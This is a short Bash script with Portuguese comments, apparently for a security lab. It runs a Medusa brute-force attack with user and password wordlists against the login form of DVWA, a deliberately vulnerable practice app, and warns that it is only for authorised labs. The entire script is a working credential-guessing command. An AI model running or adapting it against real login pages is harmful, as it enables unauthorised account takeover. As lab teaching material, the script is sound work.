#!/bin/bash
# ============================================================
# Cenário 2: Ataque de Força Bruta no formulário de login do DVWA
# ============================================================
# ATENÇÃO: execute apenas em laboratório controlado/autorizado.
#
# Antes de rodar:
# 1) Acesse o DVWA pelo navegador e ajuste o nível de segurança
#    para "low" em DVWA Security (facilita o teste didático).
# 2) Inspecione o formulário de login (F12 -> Network) para
#    confirmar os nomes dos campos (ex.: username, password)
#    e a mensagem exibida quando o login falha.

ALVO="<IP_do_DVWA>"
USUARIOS="../wordlists/usuarios.txt"
SENHAS="../wordlists/senhas.txt"

echo "[1/2] Executando força bruta no formulário web do DVWA com Medusa..."
medusa -h "$ALVO" \
       -U "$USUARIOS" \
       -P "$SENHAS" \
       -M web-form \
       -m FORM:"/dvwa/login.php" \
       -m FORM-DATA:"post?username=&password=&Login=Login" \
       -m DENY-SIGNAL:"Login failed" \
       -t 4

echo "[2/2] Validação manual:"
echo "Acesse http://$ALVO/dvwa/login.php no navegador e teste a credencial encontrada."
